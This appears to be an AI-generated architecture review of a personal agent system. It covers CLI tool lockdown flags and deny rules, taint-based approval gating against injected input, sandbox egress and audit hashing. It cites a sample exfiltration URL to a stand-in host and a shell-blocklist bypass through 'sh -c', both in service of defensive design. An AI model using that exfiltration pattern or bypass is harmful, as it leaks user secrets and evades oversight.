**Reasoning:** `claude` (60s first-byte), `codex` (60s `tool_timeout_sec`), and `agy` (180s) kill multi-minute HTTP MCP calls, Claude's `PreToolUse` `defer` works only on single-tool turns, and OS child processes cannot survive daemon restarts. Returning `PENDING_HUMAN_APPROVAL` after 20s gives instant UX when the operator is watching and zero-RAM durability across 3-day waits across all three CLIs. Per-tool-call journaling inside a turn lets crash recovery inject completed call receipts into the retried turn and block duplicate non-idempotent `(tool_name, args_hash)` executions.

**Confidence:** High.
**Would change my mind:** All three vendor CLIs shipping native restart-safe multi-tool MCP suspension.

### Q11 — Tool lockdown (Spec 05)
**Recommendation:** Spawn every CLI in an **empty `0555` directory with an empty `.git` marker** (`/tmp/munshi-empty-<id>`) to halt upward config discovery, use the verified flags below, switch `agy` to `agy -p --output-format stream-json`, and validate the active tool list on turn init. State honestly that host-CLI lockdown is **verified application-level defense-in-depth, not a kernel sandbox**, unless wrapped in OS Seatbelt/bubblewrap.

**Reasoning (verified locally):**
- **`claude 2.1.332`:** `CLAUDE_CODE_DISABLE_CLAUDE_MDS=1 CLAUDE_CODE_DISABLE_AUTO_MEMORY=1 ENABLE_CLAUDEAI_MCP_SERVERS=false claude -p --input-format stream-json --output-format stream-json --restricted --tools "" --strict-mcp-config --mcp-config <mcp.json> --disable-slash-commands --no-chrome --no-session-persistence --permission-prompts none --system-prompt <p>`. (`--tools ""` strips `Read`/`Glob`/`Grep`; cap MCP outputs `<45k` chars to avoid unreadable file spills.)
- **`codex 0.172.0`:** Use stable `codex exec --json --ephemeral --skip-git-repo-check --ignore-user-config --ignore-rules -s read-only -C /tmp/munshi-empty-<id> -c approval_policy="never" -c project_doc_max_bytes=0 -c 'mcp_servers.munshi={url="...",bearer_token_env_var="MUNSHI_MCP_TOKEN",tool_timeout_sec=30}'` plus `--disable` for `shell_tool`, `unified_exec`, `unified_exec_tty`, `browser_use`, `browser_use_external`, `computer_use`, `view_image`, `image_generation`, `apps`, `plugins`, `hooks`, `skill_search`, `sleep_tool`. *Residual risk:* undocumented non-flag internal read tools (unverified).
- **`agy 1.5.18`:** Stage `.github/agents/munshi-locked.md` (`tools: []`) and `.agents/hooks.json` (`PreToolUse` `"matcher": "*"` denying any non-`munshi` tool) in `/tmp/munshi-empty-<id>`, and run `agy -p --input-format stream-json --output-format stream-json --disable-slash-commands --sandbox --agent munshi-locked --settings '{"toolPermission":"strict","permissions":{"allow":["mcp(munshi*)"],"deny":["read_file(*)","write_file(*)","command(*)","unsandboxed(*)","read_url(*)","execute_url(*)"]}}'`. *(Do not put `mcp(*)` in `deny`, as `agy` enforces `deny > ask > allow`!)* *Residual risk:* `~/.gemini/config/` global rules discovery.

**Confidence:** High on `claude`/`agy`; Medium-High on `codex` (pending live tool-list check).
**Would change my mind:** Wrapping CLI subprocesses in `sandbox-exec` / `bwrap` hiding `$HOME` except the specific vendor auth file.

### Q12 — Subscription terms (Spec 05)
**Recommendation:** Default **`claude` ON** (single-owner personal interactive + scheduled use), **`codex` ON for interactive and opt-in for unattended cron**, and **`agy` consumer OAuth OFF by default** (enabled only with `GEMINI_API_KEY` or an explicit `i_accept_agy_consumer_tos_risk = true` flag), all with API-key / local fallbacks. Drop Spec 05's Antigravity "interactive allowed, unattended blocked" rule as invented.

**Reasoning:** Antigravity's FAQ explicitly says *"Wrapping `agy` inside third-party coding agents or applications ... is not supported under consumer plans"* and Terms forbid third-party software accessing the Service, with **no** exception for interactive runs. Conversely, Anthropic explicitly documents `claude -p` and `claude setup-token` for individual scripting/CI against subscription limits (forbidding multi-user credential routing), and OpenAI officially supports `codex login` + `codex exec` for personal developer automation within plan rate windows.

**Confidence:** High.
**Would change my mind:** Explicit written permission in Google's Antigravity terms for consumer-plan third-party agent wrappers.

### Q13 — Policy engine (`munshi-policy`, Spec 07)
**Recommendation:** `@ask` on Cedar `permit` is sound only with explicit permit-partition + separate taint step-up logic. Keep token/turn/error budgets in **separate Rust code**, stop calling `blocked_shell_binaries` a security boundary, and change the default policy so **tainted runs require `ASK` for `http_get` and `browser_read` to any domain not visited prior to taint**.

**Reasoning:**
1. *Exact evaluation order:* (a) Rust hard-budget check -> `DENY` if exceeded; (b) Cedar `is_authorized` -> `DENY` if `Decision::Deny`; (c) partition matching `reason()` permits into unannotated $P_{\text{allow}}$ and `@ask`-annotated $P_{\text{ask}}$: base result is `ALLOW` if `!P_{\text{allow}}.is_empty() || has_run_grant`, else `ASK` (so `AlwaysAllowScoped` beats broad `@ask` defaults); (d) **Step-Up Gate:** if `(tainted_untrusted_input && is_untrusted_egress_or_mutation) || over_soft_token_ask`, override `ALLOW` -> **`ASK`** unless covered by a `taint_exempt` rule or post-taint approval grant.
2. `blocked_shell_binaries` is trivially bypassed via `sh -c` or Python; OCI isolation + egress proxy are the real guardrails. Allowing tainted `GET *` permits trivial query-string exfiltration (`https://evil.tld/?secret=...`).

**Confidence:** High.
**Would change my mind:** Nothing; tainted wildcard `GET` is an immediate exfiltration hole.

### Q14 — Sandbox (Specs 06, 10)
**Recommendation:** Add a tiny **dual-homed `egress-relay` container** (`sandbox_internal` + `control_net` -> `host.docker.internal:<port>`) and communicate from `munshid` to isolated containers via **`bollard` `create_exec` stdio** over the Docker/Podman socket. Use **per-run ephemeral containers**, run official **`@playwright/mcp` (`Apache-2.0`)** plus a small in-RAM fill helper for `browser_fill_secret`, mask/pause traces around secret fills, and replace `ipc: host` with **`shm_size: "2gb"`**.

**Reasoning:** On macOS (Colima/Podman VM) and Linux, `internal: true` containers cannot reach the host proxy directly and have no host-routable IP; `bollard` `exec` stdio works identically on both platforms with zero exposed container ports while `egress-relay` provides the single audited proxy hop. Ephemeral containers eliminate cross-run state leaks. `@playwright/mcp` provides maintained `Apache-2.0` ARIA snapshots and traces (while custom in-RAM secret injection avoids writing `.secrets` files inside the container). CSS `-webkit-text-security: disc` + pausing trace snapshots prevents password leaks in `.zip` archives, and `shm_size: "2gb"` avoids Chromium crashes without `ipc: host` namespace sharing.

**Confidence:** High.
**Would change my mind:** Moving to dedicated microVMs per run in a later release.

### Q15 — Audit (Spec 08)
**Recommendation:** Replace plain `SHA256` with **`HMAC-SHA256` (key derived from `tijori`'s Master Key in RAM, never stored in Postgres) over length-prefixed binary fields** under a serialized lock. Populate ClickHouse `munshi_audit.*` via **direct async batched inserts** (not Materialized Views over OTel spans, and never both). Make **PostgreSQL the sole system of record** so `munshid` keeps working when ClickHouse is down.

**Reasoning:** Any Postgres writer can rewrite rows and recompute unkeyed `SHA256` in milliseconds; `HMAC-SHA256` with an in-memory `tijori` key makes DB-only tampering detectable, length-prefixing eliminates concatenation collisions, and serialized appends prevent chain forks. Direct ClickHouse batch inserts avoid brittle OTel attribute-map parsing in SQL Materialized Views. Analytics downtime must buffer locally, never halt the agent—and `clickstack-local` must be dropped because it bundles SSPL MongoDB.

**Confidence:** High.
**Would change my mind:** Nothing; unkeyed DB hash chains do not resist DB writers.

### Q16 — MCP server (`munshi-mcp`, Spec 05)
**Recommendation:** Use the official **`rmcp` SDK (`MIT OR Apache-2.0`, `transport-streamable-http-server` on Axum)** behind a single Tower/dispatch middleware enforcing capability tokens, Cedar policy, journaling, and `SecretScrubber`. Add missing surgical file/search tools, richer browser interaction tools, and `ask_human`.

**Reasoning:** `rmcp` handles Streamable HTTP session/header/cancellation subtleties across `claude`, `codex`, and `agy` while central middleware preserves single-chokepoint security. Because native CLI tools are disabled, Spec 05 §4 is missing `workspace_list_dir`, `workspace_glob`, `workspace_grep`, line-ranged `workspace_read_file`, diff-based `workspace_edit_file`, `browser_select_option`, `browser_press_key`, `browser_wait_for`, `browser_tabs`, `ask_human`, and `channel_send_message`.

**Confidence:** High.
**Would change my mind:** A license or soundness regression in `rmcp` (easily isolated inside `munshi-mcp`).

### Q17 — Quality gates (`CLAUDE.md` §1.4)
**Recommendation:** Neither `<2s` `--workspace --lib` nor `95%` `--workspace --lib` coverage is achievable as written. Split into: (1) a **`<3s` unit loop** (`[profile.test.package."*"] opt-level = 2`, fast test KDF, 300-point HNSW smoke) enforcing **`>=92%` `--lib` coverage on pure domain crates only**, and (2) a **`<90s` CI/integration gate** running `--release` 5,000-vector Recall@10, `proptest`, Argon2id KATs, and live Postgres/OCI contract tests at **`>=85%` combined workspace coverage**.

**Reasoning:** Unoptimized Argon2id and 18× 5k HNSW builds take 20–60s, and thin adapter crates (`*-pg`, `munshi-sandbox`, `munshi-channels`) cannot cover SQL/Docker/socket code in zero-I/O `--lib` tests without writing fake tautologies.

**Confidence:** High.
**Would change my mind:** Nothing; physics of debug-mode Argon2id/HNSW and zero-I/O adapter crates make the original gate self-contradictory.

### Q18 — Scope and build order (Specs 00, 11)
**Recommendation:** Cut the 25-crate, 9-phase engines-first plan down to **~12 crates built vertical-slice first** for v0.1: drop Valkey, `*-redb`, `suraagh-qdrant`, ClickStack/FerretDB containers, multi-worker replica sync, `@tribunal`, and Slack/Discord. Estimate **~45k–58k LoC** (including tests) for the full 25-crate spec, or **~22k–30k LoC** for the trimmed v0.1.

**Reasoning:**
1. *Build order:* **Stage 1:** `zaamin-core`/`pg` (`LISTEN/NOTIFY`) + `munshi-mcp` (`rmcp`) + locked-down `ClaudeCliHarness` + agent loop proving live MCP + 20s/`Awakeable` approval. **Stage 2:** `tijori-core`/`pg` + `munshi-policy` + `munshi-sandbox` (`bollard` + `@playwright/mcp` + `egress-relay`). **Stage 3:** `silsila-core`/`pg` + `nuqta-core`/`hnsw`/`pg` + `munshi-embed` (`candle`) + Postgres FTS hybrid recall. **Stage 4:** `CodexExecHarness`, HMAC audit chain, HARM UI, and Telegram adapter.
2. *LoC realism:* Spec 01's "~900 lines" estimate ignores migrations, fenced SQL, cron/timezones, `MemJournal`, contract macros, and 95%-coverage `proptest` suites (~3.5k–4.5k LoC for `zaamin` alone).

**Confidence:** High.
**Would change my mind:** Prioritizing standalone crates.io library releases ahead of shipping a working agent.

### Q19 — Missing specs
**Recommendation:** Write five missing specs before coding: (1) **Agent Turn Loop & Cross-Vendor Transcript Compiler**, (2) **`0005_munshi_control_plane.sql`**, (3) **Skills Format & Registry**, (4) **Sandbox Container Dockerfiles & Volume UID Mapping**, and (5) **Secret-Spill Redaction & Retention**.

**Reasoning:** Nothing defines how multi-turn transcripts, tool calls, and `silsila` context are stored in Postgres and re-serialized when failing over mid-run from `claude` to `codex`, how context compaction runs, what tables live in `0005_munshi_control_plane.sql`, what `skill_name`/`skill_version` mean, how `user: 10001`/`pwuser` write to mounted volumes, or how leaked secrets can be purged from Postgres rows without breaking `munshi_audit_chain` (hash `SHA256(payload)` separately from redactable payload text).

**Confidence:** High.
**Would change my mind:** Nothing; parallel coding agents will invent conflicting schemas without these.

### Q20 — Names
**Recommendation:** Pick **`daromadar`** for the public GitHub app and **`nuqta`** for the vector library.

**Reasoning:**
- **`daromadar`:** Completely free across crates.io, npm, PyPI, GitHub org/handle, and `.dev`/`.io`/`.ai`/`.sh` with zero GitHub collisions, whereas `munshi` collides directly with `munshi-ai` and existing "Munshi" AI-assistant repos (~1,300 GitHub matches).
- **`nuqta`:** Means geometric "point" (`PointId`/`PointStruct`) and has zero Rust collisions, whereas `qurb` collides directly with the active Rust project `QurbSpace` (`qurb` binary and `qurb-*` workspace crates).

**Confidence:** High on `nuqta`; Medium-High on `daromadar`.
**Would change my mind:** Keeping the project private/personal-only (where `munshi` is shorter) or shipping a short CLI alias alongside `daromadar`.

---

## Part 3

1. **Fix `zaamin` state-machine blockers (Spec 01):** Split `awakeable` into `create_awakeable` + `await_awakeable`, add monotonic `lease_epoch` fencing on all `JournalStore` writes, guard `park_on_awakeable` against early resolves, claim timed-out awakeables, and add `release_object_lock` + `cancel_run`.
2. **Fix `silsila` bi-temporality (Spec 03):** Make `valid_from_ms`, `valid_until_ms`, and `tx_from_ms` immutable; model `FunctionalSingle` updates by closing `tx_until_ms` and inserting a trimmed historical row + new row; allow scalar `Literal` targets.
3. **Close tainted `GET` exfiltration & Cedar `@ask` ambiguity (Spec 07):** Require `ASK` on `http_get` / `browser_read` to newly introduced domains whenever `tainted_untrusted_input == true`, and separate unannotated `permit`s from baseline `@ask` `permit`s and taint step-up rules.
4. **Redesign live MCP approvals & mid-turn crash safety (Specs 01, 05, 07):** Cap inline MCP `ASK` holds at 20s before returning `PENDING_HUMAN_APPROVAL` to park cleanly in `zaamin` (`0 RAM`), and journal every MCP tool call individually per turn.
5. **Apply verified CLI lockdowns & honest ToS defaults (Spec 05):** Use `claude --restricted --tools "" --strict-mcp-config`, `codex exec` with `-c mcp_servers...` and built-in features disabled, and `agy -p --output-format stream-json` with consumer-OAuth `agy` **OFF** by default.
6. **Fix sandbox networking & `ipc: host` (Specs 06, 10):** Replace `ipc: host` with `shm_size: "2gb"`, drive isolated containers via `bollard` `create_exec` stdio + `@playwright/mcp`, add the dual-homed `egress-relay` container, and mask/pause traces during `browser_fill_secret`.
7. **Harden `tijori` & audit integrity (Specs 04, 08):** Wrap a random Master Key in key slots, add an `MK`-MACed `tijori_secret_heads` table against version rollback, verify `frame.url()` + `form.action` on secret fills, rename "zero-knowledge" to "LLM-blind", and use `HMAC-SHA256` for `munshi_audit_chain`.
8. **Remove hidden SSPL MongoDB & Valkey (Specs 00, 08, 10):** Drop `clickhouse/clickstack-local` (bundles SSPL MongoDB), broken `ferretdb:2`-on-stock-Postgres, and Valkey (use Postgres `LISTEN/NOTIFY`), and add `CDLA-Permissive-2.0` / `ring` allowances to `deny.toml`.
9. **Specify missing core architecture before coding (New Spec):** Write `0005_munshi_control_plane.sql`, the agent run loop and cross-vendor transcript compiler, container Dockerfiles, chat sender allowlists, and hash-indirected redactable audit payloads.
10. **Trim v0.1 to ~12 crates and build vertical-slice first (Specs 00, 02, 11):** Implement ~700-LoC safe-Rust HNSW (`nuqta`) + `candle` (`bge-small`) + Postgres FTS hybrid recall, defer `redb`/`qdrant`/Slack/Discord, recalibrate test/coverage gates, and prove `zaamin + rmcp + claude` in Stage 1.

---

<!-- consult:metadata -->
## Consult metadata

| Field | Value |
|---|---|
| CLI | agy (1.5.18) |
| Model | gemini-4-carbon |
| Effort | high |
| Request time | 2026-11-29 13:35:36 +0900 |
| Response time | 2026-11-29 13:56:22 +0900 |
| Time spent | 20m 46s (1245.6 s) |
| Tokens used | 2,487,010 total = 290,526 new input + 2,123,115 cached input + 73,369 output (reasoning: 35,553) |
| Status | ok |
| Answer source | file written by the CLI |
| Session id | 2dcfda6f-5284-4d17-afb1-c026825a01a6 |
| Question file | ~/.consult/20261129-133413/agy/question.txt |
| Project dir | /Volumes/data/munshi |
